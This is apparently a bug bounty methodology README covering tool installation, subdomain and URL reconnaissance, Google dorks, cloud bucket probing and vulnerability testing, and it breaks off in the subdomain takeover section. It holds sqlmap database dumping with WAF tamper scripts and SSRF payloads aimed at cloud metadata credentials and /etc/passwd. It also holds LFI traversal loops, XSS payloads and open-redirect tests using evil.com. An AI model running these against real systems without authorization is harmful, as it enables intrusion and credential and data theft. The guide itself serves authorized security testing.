# 🎯 Bug Bounty Methodology 2026
### A Hunter's Complete Workflow — From Recon to Report

[![Author: Fino John](https://img.shields.io/badge/Author-Fino%20John-blue)](https://medium.com/@finofranklin)
[![Medium Post](https://img.shields.io/badge/Medium-Bug%20Bounty%20Methodology%202026-black?logo=medium)](https://medium.com/@finofranklin)
[![License: MIT](https://img.shields.io/badge/License-MIT-green.svg)]()
[![PRs Welcome](https://img.shields.io/badge/PRs-welcome-brightgreen.svg)]()

> 🔗 **Full write-up on Medium:** [Bug Bounty Methodology 2026: A Hunter's Complete Workflow From Recon to Report →](https://medium.com/@finofranklin)

---

> ⚠️ **LEGAL DISCLAIMER:** This methodology is for **authorized bug bounty programs and penetration testing only**. Only test systems you have explicit permission to test. Always read and follow the program's scope and Rules of Engagement. Unauthorized access is illegal under the CFAA and equivalent laws worldwide.

---

## 📋 Table of Contents

1. [The Full Workflow](#workflow)
2. [Environment Setup — Install Everything](#environment-setup)
3. [Phase 1 — Reconnaissance & Subdomain Enumeration](#phase-1)
4. [Phase 2 — Discovery & HTTP Probing](#phase-2)
5. [Phase 3 — Advanced Enumeration](#phase-3)
6. [Phase 4 — Vulnerability Testing](#phase-4)
7. [Phase 5 — The Two-Eye Approach](#phase-5)
8. [Phase 6 — Proof of Concept](#phase-6)
9. [Phase 7 — The Report](#phase-7)
10. [One-Liner Automation Chains](#one-liners)
11. [Complete Recon Script](#recon-script)
12. [Tools Reference](#tools-reference)
13. [Wordlists & Resources](#wordlists)

---

## Workflow

```
┌─────────────────────────────────────────────────────────────┐
│                    BUG BOUNTY PIPELINE                       │
│                                                              │
│  SCOPE REVIEW                                               │
│       ↓                                                      │
│  PHASE 1: RECONNAISSANCE                                    │
│  Passive Recon → Active Recon → Subdomain Enumeration       │
│       ↓                                                      │
│  PHASE 2: DISCOVERY                                         │
│  HTTP Probing → JS Analysis → URL Discovery                 │
│       ↓                                                      │
│  PHASE 3: ENUMERATION                                       │
│  Parameters → Cloud → APIs → Content → Infrastructure       │
│       ↓                                                      │
│  PHASE 4: TESTING                                           │
│  RCE → SQLi → SSRF → LFI → AuthBypass → IDOR → XSS         │
│       ↓                                                      │
│  PHASE 5: TWO-EYE APPROACH                                  │
│  Systematic Coverage + Curiosity-Driven Investigation        │
│       ↓                                                      │
│  PHASE 6: POC CREATION                                      │
│  Video + Screenshots + HTTP Logs                            │
│       ↓                                                      │
│  PHASE 7: REPORT                                            │
│  Executive Summary → Technical → Remediation → Evidence     │
└─────────────────────────────────────────────────────────────┘
```

**Testing Priority Order:**
```
Remote Code Execution → SQLi → SSRF → LFI → Auth Bypass
→ IDOR → Stored XSS → CSRF → Open Redirect → Info Disclosure
```

---

## Environment Setup

### System Prerequisites

```bash
# Update system
sudo apt update && sudo apt upgrade -y

# Install system dependencies
sudo apt install -y \
  curl wget git jq \
  python3 python3-pip pipx \
  ruby ruby-dev \
  nmap masscan \
  build-essential

# Install Go (required for most tools)
wget https://go.dev/dl/go1.22.0.linux-amd64.tar.gz
sudo tar -C /usr/local -xzf go1.22.0.linux-amd64.tar.gz
echo 'export PATH=$PATH:/usr/local/go/bin:~/go/bin' >> ~/.bashrc
source ~/.bashrc
go version
```

### Install All Tools — One Block

```bash
# ── GO TOOLS ──────────────────────────────────────────────────

# Subdomain Enumeration
go install -v github.com/projectdiscovery/subfinder/v2/cmd/subfinder@latest
go install -v github.com/owasp-amass/amass/v4/...@master
go install -v github.com/tomnomnom/assetfinder@latest
go install -v github.com/hakluke/hakrawler@latest

# DNS Tools
go install -v github.com/projectdiscovery/dnsx/cmd/dnsx@latest
go install -v github.com/projectdiscovery/shuffledns/cmd/shuffledns@latest
go install -v github.com/d3mondev/puredns/v2@latest
go install -v github.com/projectdiscovery/alterx/cmd/alterx@latest

# HTTP Probing
go install -v github.com/projectdiscovery/httpx/cmd/httpx@latest
go install -v github.com/tomnomnom/httprobe@latest

# URL Discovery
go install -v github.com/lc/gau/v2/cmd/gau@latest
go install -v github.com/tomnomnom/waybackurls@latest
go install -v github.com/projectdiscovery/katana/cmd/katana@latest

# Crawling
go install -v github.com/jaeles-project/gospider@latest

# Scanning & Vulnerability
go install -v github.com/projectdiscovery/nuclei/v3/cmd/nuclei@latest
go install -v github.com/projectdiscovery/naabu/v2/cmd/naabu@latest
go install -v github.com/hahwul/dalfox/v2@latest

# Fuzzing
go install -v github.com/ffuf/ffuf/v2@latest

# API Discovery
go install -v github.com/assetnote/kiterunner/cmd/kr@latest

# Screenshots
go install -v github.com/sensepost/gowitness@latest

# Utilities
go install -v github.com/tomnomnom/anew@latest
go install -v github.com/tomnomnom/qsreplace@latest
go install -v github.com/tomnomnom/unfurl@latest
go install -v github.com/tomnomnom/gf@latest

# Subdomain Takeover
go install -v github.com/PentestPad/subzy@latest

# Infrastructure
go install -v github.com/projectdiscovery/uncover/cmd/uncover@latest
go install -v github.com/projectdiscovery/asnmap/cmd/asnmap@latest
go install -v github.com/projectdiscovery/mapcidr/cmd/mapcidr@latest

# Verify Go PATH
echo 'export PATH=$PATH:~/go/bin' >> ~/.bashrc && source ~/.bashrc
```

```bash
# ── PYTHON TOOLS ──────────────────────────────────────────────

# Parameter Discovery
pip3 install arjun --break-system-packages
pip3 install paramspider --break-system-packages

# Directory Brute Force
pip3 install dirsearch --break-system-packages

# SQLi
pip3 install sqlmap --break-system-packages

# JS Analysis
pip3 install linkfinder --break-system-packages  
# OR clone: git clone https://github.com/GerbenJavado/LinkFinder.git

# Secrets in JS
git clone https://github.com/m4ll0k/SecretFinder.git ~/tools/SecretFinder
pip3 install -r ~/tools/SecretFinder/requirements.txt --break-system-packages

# GitHub Dorking
git clone https://github.com/obheda12/GitDorker.git ~/tools/GitDorker
pip3 install -r ~/tools/GitDorker/requirements.txt --break-system-packages

# Cloud Enumeration
git clone https://github.com/initstring/cloud_enum.git ~/tools/cloud_enum
pip3 install -r ~/tools/cloud_enum/requirements.txt --break-system-packages

# Waymore (better archive URLs)
pip3 install waymore --break-system-packages
```

```bash
# ── RUST / APT TOOLS ──────────────────────────────────────────

# Feroxbuster (recursive content discovery)
sudo apt install -y feroxbuster
# OR:
# curl -sL https://raw.githubusercontent.com/epi052/feroxbuster/main/install-nix.sh | bash

# Massdns (dependency for shuffledns/puredns)
git clone https://github.com/blechschmidt/massdns.git ~/tools/massdns
cd ~/tools/massdns && make && sudo cp bin/massdns /usr/local/bin/

# Ghauri (advanced SQLi)
pip3 install ghauri --break-system-packages
# OR:
# git clone https://github.com/r0oth3x49/ghauri.git ~/tools/ghauri
# cd ~/tools/ghauri && pip3 install -r requirements.txt

# AWS CLI (for S3/cloud testing)
sudo apt install -y awscli

# Burp Suite Community (manual proxy)
# Download: https://portswigger.net/burp/communitydownload
```

```bash
# ── GF PATTERNS (grep-based vulnerability filtering) ──────────
# Required for gf commands used in Phase 4
mkdir -p ~/.gf
git clone https://github.com/1ndianl33t/Gf-Patterns.git ~/tools/Gf-Patterns
cp ~/tools/Gf-Patterns/*.json ~/.gf/

# Verify gf is working
gf --list
```

```bash
# ── WORDLISTS ─────────────────────────────────────────────────
# SecLists — the standard wordlist collection
sudo apt install seclists
# OR:
git clone https://github.com/danielmiessler/SecLists.git ~/wordlists/SecLists

# DNS resolvers (required by shuffledns/puredns)
wget https://raw.githubusercontent.com/trickest/resolvers/main/resolvers.txt \
  -O ~/wordlists/resolvers.txt

# Subdomain wordlists
wget https://wordlists-cdn.assetnote.io/data/manual/best-dns-wordlist.txt \
  -O ~/wordlists/best-dns-wordlist.txt

# Nuclei templates update
nuclei -update-templates
```

### Verify Installation

```bash
# Quick check — all tools should print version/help
subfinder -version
httpx -version
nuclei -version
katana -version
ffuf -version
dnsx -version
gau --version
dalfox version
feroxbuster --version
gowitness version
```

---

## Phase 1

### 1.1 — Scope Review (Do This First)

```bash
# Before ANY recon:
# 1. Read the full program policy on HackerOne / Bugcrowd
# 2. Note: in-scope domains, out-of-scope domains, excluded paths
# 3. Note: test account credentials (if provided)
# 4. Note: responsible disclosure timeline
# 5. Note: any rate-limiting / testing-hours restrictions

# Create a working directory for the target
mkdir -p ~/bugbounty/TARGET/{recon,subs,urls,params,vulns,pocs,report}
cd ~/bugbounty/TARGET
export TARGET="target.com"
```

### 1.2 — Passive Subdomain Enumeration

**Passive recon pulls from public sources without touching the target.**

```bash
# Subfinder — fastest passive enumeration (pulls from 50+ sources)
subfinder -d $TARGET -silent -all -recursive \
  -o recon/subfinder_subs.txt

# Amass — deep passive mode (slower but comprehensive)
amass enum -passive -d $TARGET \
  -o recon/amass_passive_subs.txt

# Asset Finder — fast multi-source passive
assetfinder --subs-only $TARGET \
  | tee recon/assetfinder_subs.txt

# CRT.sh — certificate transparency logs
curl -s "https://crt.sh/?q=%25.$TARGET&output=json" \
  | jq -r '.[].name_value' \
  | sed 's/\*\.//' \
  | sort -u \
  | tee recon/crtsh_subs.txt

# URLScan.io — historical scan data
curl -s "https://urlscan.io/api/v1/search/?q=domain:$TARGET&size=10000" \
  | jq -r '.results[]?.page?.domain // empty' \
  | grep "\.$TARGET$" \
  | sort -u \
  | tee recon/urlscan_subs.txt

# VirusTotal (requires free API key)
# curl -s "https://www.virustotal.com/vtapi/v2/domain/report?domain=$TARGET&apikey=YOUR_VT_KEY" \
#   | jq -r '.subdomains[]?' | tee recon/vt_subs.txt

# GitHub subdomain leakage (requires GitHub token)
# git clone https://github.com/gwen001/github-subdomains.git ~/tools/github-subdomains
# python3 ~/tools/github-subdomains/github-subdomains.py \
#   -d $TARGET -t YOUR_GITHUB_TOKEN \
#   -o recon/github_subs.txt

# Merge all passive results
cat recon/*_subs.txt \
  | sort -u \
  | anew subs/all_passive_subs.txt

echo "[+] Total passive subdomains: $(wc -l < subs/all_passive_subs.txt)"
```

### 1.3 — Active Subdomain Enumeration

**Active recon resolves, brute-forces, and generates permutations.**

```bash
# PureDNS — fast resolution with wildcard filtering (recommended)
puredns resolve subs/all_passive_subs.txt \
  -r ~/wordlists/resolvers.txt \
  -w subs/resolved_subs.txt

# ShuffleDNS — wrapper around massdns for mass resolution
shuffledns -d $TARGET \
  -list subs/all_passive_subs.txt \
  -r ~/wordlists/resolvers.txt \
  -o subs/shuffledns_resolved.txt

# DNSX — verify live subdomains and get A records
dnsx -l subs/resolved_subs.txt \
  -resp -a -cname \
  -o subs/dnsx_resolved.txt

# Subdomain brute-force with PureDNS + SecLists wordlist
puredns bruteforce ~/wordlists/SecLists/Discovery/DNS/subdomains-top1million-5000.txt \
  $TARGET \
  -r ~/wordlists/resolvers.txt \
  -w subs/brute_subs.txt

# Permutation scanning with AlterX (finds sub.sub.target.com patterns)
cat subs/resolved_subs.txt \
  | alterx \
  | dnsx -silent \
  | anew subs/alterx_subs.txt

# FFuF subdomain brute-force (alternative method)
ffuf -u "https://FUZZ.$TARGET" \
  -w ~/wordlists/SecLists/Discovery/DNS/subdomains-top1million-5000.txt \
  -t 50 -mc 200,301,302,403 \
  -o subs/ffuf_subs.json

# Reverse DNS — find more assets from resolved IPs
dnsx -l subs/dnsx_resolved.txt \
  -ptr -resp-only \
  -o subs/reverse_dns.txt

# ASN enumeration — map entire IP ranges
asnmap -d $TARGET \
  | dnsx -silent \
  | tee subs/asn_subs.txt

# Merge everything into master list
cat subs/*.txt subs/*.json 2>/dev/null \
  | grep -v "^#\|^\[" \
  | sort -u \
  | anew subs/MASTER_subs.txt

echo "[+] Total unique subdomains: $(wc -l < subs/MASTER_subs.txt)"
```

### 1.4 — Single-Target Scope (No Wildcards)

```bash
# When scope is one specific domain (not *.target.com):

# Archive URL mining
gau $TARGET --subs \
  | anew urls/gau_results.txt

waybackurls $TARGET \
  | anew urls/wayback_results.txt

waymore -i $TARGET -mode U \
  -oU urls/waymore_results.txt

# Active crawl
katana -u "https://$TARGET" \
  -silent -jc -kf all -depth 3 \
  -o urls/katana_results.txt

echo "https://$TARGET" \
  | hakrawler -depth 3 -plain -js \
  | tee urls/hakrawler_results.txt

# Gospider crawl
gospider -s "https://$TARGET" \
  -d 3 --blacklist ".(jpg|jpeg|gif|css|png|ttf|woff|woff2|svg|pdf)" \
  -o recon/gospider/

# Validate all discovered URLs are live
cat urls/katana_results.txt urls/wayback_results.txt \
  | httpx -silent \
  | tee urls/live_urls.txt

echo "[+] Live URLs: $(wc -l < urls/live_urls.txt)"
```

---

## Phase 2

### 2.1 — HTTP Probing

```bash
# Full probe — get status codes, titles, tech stack
httpx -l subs/MASTER_subs.txt \
  -p 80,443,8080,8443,8888,9000,9090 \
  -silent -title -sc -ip -tech-detect \
  -o recon/live_websites.txt

# Filter immediately for high-value targets
echo "=== LOGIN / ADMIN PANELS ==="
grep -i "login\|admin\|portal\|dashboard\|console\|manage" \
  recon/live_websites.txt | tee recon/admin_panels.txt

echo "=== INTERESTING STATUS CODES ==="
grep " \[403\]\| \[401\]" recon/live_websites.txt \
  | tee recon/forbidden_pages.txt  # 403s often bypassable

# Screenshot all live targets for visual triage
gowitness file -f recon/live_websites.txt \
  --screenshot-path recon/screenshots/ \
  --disable-logging

# Port scan live hosts with naabu
httpx -l subs/MASTER_subs.txt -silent -ip \
  | awk '{print $NF}' | sort -u \
  | tee recon/live_ips.txt

naabu -l recon/live_ips.txt \
  -p 80,443,8080,8443,8888,3000,4443,9200,6379,5432,27017 \
  -silent -o recon/open_ports.txt
```

### 2.2 — JavaScript Analysis

```bash
# Extract all JS file URLs from live hosts
cat recon/live_websites.txt \
  | waybackurls \
  | grep "\.js$\|\.js?" \
  | sort -u \
  | tee recon/js_files.txt

# Also get JS from current crawl
katana -list recon/live_websites.txt \
  -jc -ef css,png,jpg,svg \
  | grep "\.js" \
  | anew recon/js_files.txt

# Filter to confirmed live JS files
cat recon/js_files.txt \
  | httpx -mc 200 -silent \
  | tee recon/live_js_files.txt

echo "[+] Live JS files: $(wc -l < recon/live_js_files.txt)"

# Extract endpoints from JS files
cat recon/live_js_files.txt | while read url; do
  python3 ~/tools/linkfinder/linkfinder.py -i "$url" -o cli 2>/dev/null
done | sort -u | tee recon/js_endpoints.txt

# OR use xnLinkFinder (faster)
# xnLinkFinder -i recon/live_js_files.txt -o recon/js_endpoints.txt

# Hunt for secrets in JS
cat recon/live_js_files.txt | while read url; do
  python3 ~/tools/SecretFinder/SecretFinder.py -i "$url" -o cli 2>/dev/null
done | tee recon/js_secrets.txt

# Use nuclei for JS exposure templates
nuclei -l recon/live_js_files.txt \
  -t exposures/ \
  -severity medium,high,critical \
  -o recon/nuclei_js_exposures.txt

# GF patterns — find specific sensitive patterns
cat recon/js_files.txt | gf aws-keys  | tee recon/potential_aws_keys.txt
cat recon/js_files.txt | gf urls      | tee recon/js_urls.txt
cat recon/js_files.txt | gf secrets   | tee recon/js_secret_patterns.txt

# Validate any extracted API keys
# curl -s -H "Authorization: Bearer EXTRACTED_KEY" https://api.example.com/me
```

### 2.3 — Google Dorking

```bash
# Run these manually in a browser (or use automated tools)
# Replace target.com with your target

# ── ADMIN & LOGIN PAGES ──
site:*.target.com inurl:admin
site:*.target.com inurl:login
site:*.target.com inurl:portal
site:*.target.com inurl:dashboard
site:*.target.com inurl:manager

# ── SENSITIVE FILE EXTENSIONS ──
site:target.com ext:env
site:target.com ext:yaml OR ext:yml
site:target.com ext:ini
site:target.com ext:conf
site:target.com ext:config
site:target.com ext:sql
site:target.com ext:backup OR ext:bak
site:target.com ext:log

# ── EXPOSED KEYS & CERTIFICATES ──
site:target.com "BEGIN RSA PRIVATE KEY"
site:target.com "BEGIN CERTIFICATE"
site:target.com "api_key" OR "apikey" OR "api-key"
site:target.com inurl:".git"

# ── SUBDOMAINS & PATHS ──
site:*.target.com -www
site:target.com inurl:staging OR inurl:dev OR inurl:test
site:target.com inurl:/api/

# ── ERROR PAGES & DEBUG ──
site:target.com "SQL syntax" OR "mysql_fetch"
site:target.com "Warning: include" OR "Warning: require"
site:target.com intitle:"Index of"

# ── AUTOMATED GITHUB DORKING ──
python3 ~/tools/GitDorker/GitDorker.py \
  -tf ~/tools/GitDorker/Dorks/alldorksv3 \
  -d $TARGET \
  -t YOUR_GITHUB_TOKEN \
  -o recon/github_dorks.txt
```

### 2.4 — URL Discovery

```bash
# Full URL collection from multiple sources
gau --subs $TARGET \
  | anew urls/gau_urls.txt

waybackurls $TARGET \
  | anew urls/wayback_urls.txt

waymore -i $TARGET -mode U \
  -oU urls/waymore_urls.txt

# Deep katana crawl on all live hosts
katana -list recon/live_websites.txt \
  -jc -kf all -depth 3 -silent \
  -xhr -ef woff,css,png,svg,jpg,jpeg,gif \
  -o urls/katana_urls.txt

# Gospider on live hosts
gospider -S recon/live_websites.txt \
  -d 3 -c 5 \
  --blacklist ".(jpg|jpeg|gif|css|png|ttf|woff|woff2|svg|pdf)" \
  -o recon/gospider/

# Merge, deduplicate, filter out static assets
cat urls/*.txt \
  | sort -u \
  | grep -v "\.(jpg|jpeg|gif|css|tif|tiff|png|ttf|woff|woff2|ico|svg|pdf|mp4|mp3)$" \
  | uro \
  | tee urls/ALL_urls_deduped.txt

echo "[+] Total unique URLs: $(wc -l < urls/ALL_urls_deduped.txt)"

# Filter to only URLs with parameters (injection points)
cat urls/ALL_urls_deduped.txt \
  | grep "=" \
  | tee params/parameterized_urls.txt

echo "[+] URLs with parameters: $(wc -l < params/parameterized_urls.txt)"
```

---

## Phase 3

### 3.1 — Parameter Discovery

```bash
# Arjun — intelligent HTTP parameter discovery
# Tests GET and POST for hidden parameters
arjun -u "https://$TARGET" \
  -m GET,POST \
  --stable \
  -o params/arjun_params.json

# Run on all live hosts
cat recon/live_websites.txt | while read host; do
  arjun -u "$host" -m GET,POST --stable -q \
    >> params/arjun_all.txt 2>/dev/null
done

# ParamSpider — mine parameters from web archives
paramspider -d $TARGET \
  --exclude woff,css,js,png,jpg,svg \
  --output params/paramspider_params.txt

# FFuF parameter brute-force
ffuf -u "https://$TARGET/FUZZ=test" \
  -w ~/wordlists/SecLists/Discovery/Web-Content/burp-parameter-names.txt \
  -t 50 -mc 200,301,302,400 \
  -fs 0 \
  -o params/ffuf_params.json

# Extract parameters from all archived URLs
cat urls/ALL_urls_deduped.txt \
  | unfurl --unique keys \
  | sort | uniq -c | sort -rn \
  | tee params/url_param_names.txt

# Build a master parameterized URL list
cat params/paramspider_params.txt params/arjun_all.txt \
  | grep "=" \
  | sort -u \
  | tee params/MASTER_params.txt

echo "[+] Total parameterized endpoints: $(wc -l < params/MASTER_params.txt)"
```

### 3.2 — Cloud Asset Enumeration

```bash
# Cloud Enum — test S3, Azure Blob, GCP Storage simultaneously
python3 ~/tools/cloud_enum/cloud_enum.py \
  -k $TARGET \
  --disable-azure --disable-gcp \
  -o recon/s3_buckets.txt

# Try common naming patterns manually
COMPANY=$(echo $TARGET | cut -d. -f1)
for bucket in \
  "$COMPANY" \
  "$COMPANY-backup" \
  "$COMPANY-dev" \
  "$COMPANY-staging" \
  "$COMPANY-prod" \
  "$COMPANY-assets" \
  "$COMPANY-media" \
  "$COMPANY-static" \
  "$COMPANY-uploads" \
  "$COMPANY-files" \
  "$COMPANY-data"; do
  aws s3 ls s3://$bucket --no-sign-request 2>/dev/null \
    && echo "[OPEN] s3://$bucket" \
    || echo "[CLOSED] s3://$bucket"
done

# Dump accessible S3 bucket (ONLY if open/misconfigured — within scope)
# aws s3 sync s3://BUCKET_NAME ./loot/s3_dump/ --no-sign-request

# GCP Storage
# for bucket in "$COMPANY" "$COMPANY-backup"; do
#   curl -s "https://storage.googleapis.com/$bucket/" | grep -v "NoSuchBucket"
# done

# Check for Azure Blob
# curl -s "https://$COMPANY.blob.core.windows.net/" | grep -v "ResourceNotFound"

# S3Scanner
# python3 ~/tools/s3scanner/s3scanner.py \
#   --buckets recon/potential_buckets.txt \
#   --out recon/s3scanner_results.txt
```

### 3.3 — Content Discovery

```bash
# Feroxbuster — fast recursive content discovery (Rust-based)
feroxbuster -u "https://$TARGET" \
  -w ~/wordlists/SecLists/Discovery/Web-Content/raft-large-directories.txt \
  -t 50 -r \
  --depth 3 \
  -x php,html,js,json,txt,xml,asp,aspx,jsp \
  --filter-status 404 \
  -o recon/feroxbuster_results.txt

# Dirsearch — multi-extension content discovery
dirsearch -u "https://$TARGET" \
  -w ~/wordlists/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt \
  -e php,html,js,json,txt,xml \
  -x 404,503 \
  --format json \
  -o recon/dirsearch_results.json

# FFuF — flexible fuzzing (FUZZ placeholder)
ffuf -u "https://$TARGET/FUZZ" \
  -w ~/wordlists/SecLists/Discovery/Web-Content/raft-large-files.txt \
  -mc 200,204,301,302,307,401,403 \
  -recursion -recursion-depth 3 \
  -t 50 \
  -o recon/ffuf_content.json

# Look for backup files, config files, git exposure
for path in ".git/HEAD" ".env" "config.php" "web.config" \
            "robots.txt" "sitemap.xml" "swagger.json" \
            "api-docs" "phpinfo.php" ".DS_Store" \
            "backup.zip" "admin.php" "wp-config.php"; do
  status=$(curl -s -o /dev/null -w "%{http_code}" "https://$TARGET/$path")
  if [[ "$status" != "404" && "$status" != "000" ]]; then
    echo "[!] Found: https://$TARGET/$path [$status]"
  fi
done
```

### 3.4 — API Enumeration

```bash
# Kiterunner — API route discovery using real-world route signatures
kr scan "https://api.$TARGET" \
  -w ~/tools/kiterunner/routes-large.kite \
  -t 30 \
  -o recon/api_routes.txt

# Also scan with assetnote wordlist
kr scan "https://$TARGET" \
  -w ~/tools/kiterunner/routes-large.kite \
  --fail-status-codes 400,401,404,403,501,502,426 \
  -o recon/api_routes_main.txt

# FFuF API path fuzzing
ffuf -u "https://$TARGET/api/FUZZ" \
  -w ~/wordlists/SecLists/Discovery/Web-Content/api/api-endpoints.txt \
  -mc 200,201,204,301,302,401,403 \
  -t 50 \
  -o recon/api_ffuf.json

# Check for common API versions
for version in v1 v2 v3 api api/v1 api/v2 rest graphql; do
  status=$(curl -s -o /dev/null -w "%{http_code}" "https://$TARGET/$version")
  [[ "$status" != "404" ]] && echo "[+] API path: /$version [$status]"
done

# Look for exposed Swagger / OpenAPI docs
for path in \
  "swagger.json" "swagger.yaml" \
  "api-docs" "api-docs.json" \
  "openapi.json" "openapi.yaml" \
  "v1/api-docs" "v2/api-docs" \
  "swagger-ui.html" "swagger-ui/index.html"; do
  status=$(curl -s -o /dev/null -w "%{http_code}" "https://$TARGET/$path")
  [[ "$status" == "200" ]] && echo "[!!] Swagger/OpenAPI found: /$path"
done
```

### 3.5 — Infrastructure Mapping

```bash
# Shodan — internet-wide search (requires free API key)
shodan search "hostname:$TARGET" \
  --fields ip_str,port,hostnames,org \
  | tee recon/shodan_results.txt

shodan search "ssl:$TARGET" \
  --fields ip_str,port,ssl \
  | tee recon/shodan_ssl.txt

# Uncover — multi-engine search (Shodan + Censys + Fofa)
uncover -q "hostname:$TARGET" -e shodan,censys -o recon/uncover_results.txt
uncover -q "ssl.cert.subject.cn:$TARGET" -e shodan -o recon/uncover_ssl.txt

# ASN to IP range mapping
asnmap -d $TARGET -silent \
  | tee recon/asn_ranges.txt

# Map CIDR to IPs and probe
cat recon/asn_ranges.txt \
  | mapcidr -silent \
  | httpx -silent -title -sc \
  | tee recon/cidr_live_hosts.txt

# WHOIS for additional org details
whois $TARGET | grep -i "org\|netrange\|cidr\|address" | head -20

# Check for subdomain takeover vulnerabilities
subzy run --targets subs/MASTER_subs.txt \
  --hide_fails \
  | tee recon/takeover_check.txt
```

---

## Phase 4

### 4.1 — Automated Scanning with Nuclei

```bash
# Full nuclei scan on all live hosts (run this first)
nuclei -l recon/live_websites.txt \
  -severity critical,high,medium \
  -rate-limit 50 \
  -c 20 \
  -o vulns/nuclei_all.txt

# Specific template categories
nuclei -l recon/live_websites.txt -t cves/        -o vulns/nuclei_cves.txt
nuclei -l recon/live_websites.txt -t exposures/   -o vulns/nuclei_exposures.txt
nuclei -l recon/live_websites.txt -t misconfigured/ -o vulns/nuclei_misconfig.txt
nuclei -l recon/live_websites.txt -t takeovers/   -o vulns/nuclei_takeovers.txt
nuclei -l recon/live_websites.txt -t technologies/ -o vulns/nuclei_tech.txt

# Technology-specific scans
nuclei -l recon/live_websites.txt -tags wordpress  -o vulns/nuclei_wordpress.txt
nuclei -l recon/live_websites.txt -tags jenkins    -o vulns/nuclei_jenkins.txt
nuclei -l recon/live_websites.txt -tags jira       -o vulns/nuclei_jira.txt
nuclei -l recon/live_websites.txt -tags grafana    -o vulns/nuclei_grafana.txt
nuclei -l recon/live_websites.txt -tags apache     -o vulns/nuclei_apache.txt
nuclei -l recon/live_websites.txt -tags nginx      -o vulns/nuclei_nginx.txt

# JS file exposure scan
nuclei -l recon/live_js_files.txt \
  -t exposures/ \
  -severity medium,high,critical \
  -o vulns/nuclei_js.txt

# Update templates regularly
nuclei -update-templates
```

### 4.2 — XSS Testing

```bash
# GF patterns to find XSS candidates
cat urls/ALL_urls_deduped.txt \
  | gf xss \
  | tee params/xss_candidates.txt

# Dalfox — automated XSS scanner with WAF bypass
# Single URL
dalfox url "https://$TARGET/search?q=test" \
  --waf-bypass \
  --output vulns/dalfox_results.txt

# Pipe mode — scan all XSS candidates
cat params/xss_candidates.txt \
  | dalfox pipe \
  --waf-bypass \
  --output vulns/dalfox_all.txt

# From Gospider output
gospider -s "https://$TARGET" -d 2 -q \
  | grep -v "?.*=\|<\|>" \
  | grep "=" \
  | qsreplace -a \
  | dalfox pipe \
  --output vulns/dalfox_gospider.txt

# Manual payload testing (via Burp Repeater is better)
# Basic payloads to try:
# <script>alert(1)</script>
# "><script>alert(document.domain)</script>
# javascript:alert(1)
# '"><img src=x onerror=alert(1)>
# "><svg onload=alert(1)>
# {{7*7}}  <- template injection test
```

### 4.3 — SQL Injection

```bash
# GF patterns to find SQLi candidates
cat urls/ALL_urls_deduped.txt \
  | gf sqli \
  | tee params/sqli_candidates.txt

# SQLMap — automated SQLi (use with caution on rate limits)
# From URL list
sqlmap -m params/sqli_candidates.txt \
  --batch \
  --random-agent \
  --level 3 --risk 2 \
  --dbs \
  -o vulns/sqlmap_results/

# Single URL with full flags
sqlmap -u "https://$TARGET/page?id=1" \
  --batch \
  --random-agent \
  --level 5 --risk 3 \
  --tamper=space2comment,randomcase \
  --dbs

# From Burp Suite saved request file
# sqlmap -r request.txt --batch --dbs

# Ghauri — faster, more modern alternative to sqlmap
ghauri -u "https://$TARGET/page?id=1" \
  --level 3 \
  --dbs \
  --batch \
  --confirm

# One-liner: find SQLi candidates and scan
cat subs/MASTER_subs.txt \
  | httpx -silent \
  | katana -silent -jc \
  | grep "=" \
  | anew params/sqli_targets.txt \
  && sqlmap -m params/sqli_targets.txt --batch --random-agent --dbs
```

### 4.4 — SSRF Testing

```bash
# GF patterns to find SSRF candidates
cat urls/ALL_urls_deduped.txt \
  | gf ssrf \
  | tee params/ssrf_candidates.txt

# Set up Burp Collaborator or interactsh listener
# interactsh-client -v | tee interactsh_log.txt

INTERACTSH_URL="YOUR_INTERACTSH_OR_BURP_COLLAB_URL"

# Basic SSRF payloads to test in URL parameters
SSRF_PAYLOADS=(
  "http://$INTERACTSH_URL"
  "https://$INTERACTSH_URL"
  "http://169.254.169.254/latest/meta-data/"
  "http://169.254.169.254/latest/meta-data/iam/security-credentials/"
  "http://localhost:80"
  "http://127.0.0.1:22"
  "http://[::1]:80"
  "file:///etc/passwd"
  "dict://127.0.0.1:6379/INFO"
)

cat params/ssrf_candidates.txt | while read url; do
  for payload in "${SSRF_PAYLOADS[@]}"; do
    encoded_payload=$(python3 -c "import urllib.parse; print(urllib.parse.quote('$payload'))")
    result=$(curl -s -o /dev/null -w "%{http_code}" \
      "$(echo $url | qsreplace $encoded_payload)")
    echo "$result $url -> $payload"
  done
done | tee vulns/ssrf_results.txt
```

### 4.5 — LFI / Path Traversal

```bash
# GF patterns
cat urls/ALL_urls_deduped.txt \
  | gf lfi \
  | tee params/lfi_candidates.txt

# Automated LFI testing
cat params/lfi_candidates.txt \
  | qsreplace "/etc/passwd" \
  | xargs -I@ curl -s @ \
  | grep "root:x:" \
  | tee vulns/lfi_results.txt

# More traversal payloads
LFI_PAYLOADS=(
  "../../../../etc/passwd"
  "....//....//....//etc/passwd"
  "%2F%2F%2F%2Fetc%2Fpasswd"
  "..%252F..%252Fetc%252Fpasswd"
  "/etc/passwd%00"
)

cat params/lfi_candidates.txt | while read url; do
  for payload in "${LFI_PAYLOADS[@]}"; do
    result=$(curl -s "$(echo $url | qsreplace $payload)")
    if echo "$result" | grep -q "root:x:"; then
      echo "[LFI FOUND] $url with payload: $payload"
    fi
  done
done | tee vulns/lfi_detailed.txt
```

### 4.6 — Open Redirect

```bash
# GF patterns
cat urls/ALL_urls_deduped.txt \
  | gf redirect \
  | tee params/redirect_candidates.txt

# Find redirect params: ?url= ?redirect= ?return= ?next= etc
cat urls/ALL_urls_deduped.txt \
  | grep -Ei "(\?|&)(url|redirect|return|next|goto|link|dest|destination|target|redir|forward)=" \
  | tee params/open_redirect_candidates.txt

# Test with evil.com payload
cat params/open_redirect_candidates.txt \
  | qsreplace "https://evil.com" \
  | xargs -I@ curl -I -s @ 2>/dev/null \
  | grep -B5 "evil.com\|Location:" \
  | tee vulns/open_redirect_results.txt

# Also try: //evil.com /\/evil.com evil.com%0D%0Alocation:evil.com
```

### 4.7 — CSRF Testing

```bash
# Find CSRF candidates (forms, state-changing endpoints)
cat urls/ALL_urls_deduped.txt \
  | gf csrf \
  | tee params/csrf_candidates.txt

# Manual check: intercept form submissions in Burp and:
# 1. Check if CSRF token present in request
# 2. If yes: try removing it / changing it
# 3. If no: test if state-changing action works without token
# 4. Check SameSite cookie attribute (None = potentially exploitable)
```

### 4.8 — Subdomain Takeover

```bash
# Nuclei takeover templates
nuclei -l subs/MASTER_subs.txt \
  -t takeovers/ \
  -o vulns/nuclei_takeovers.txt

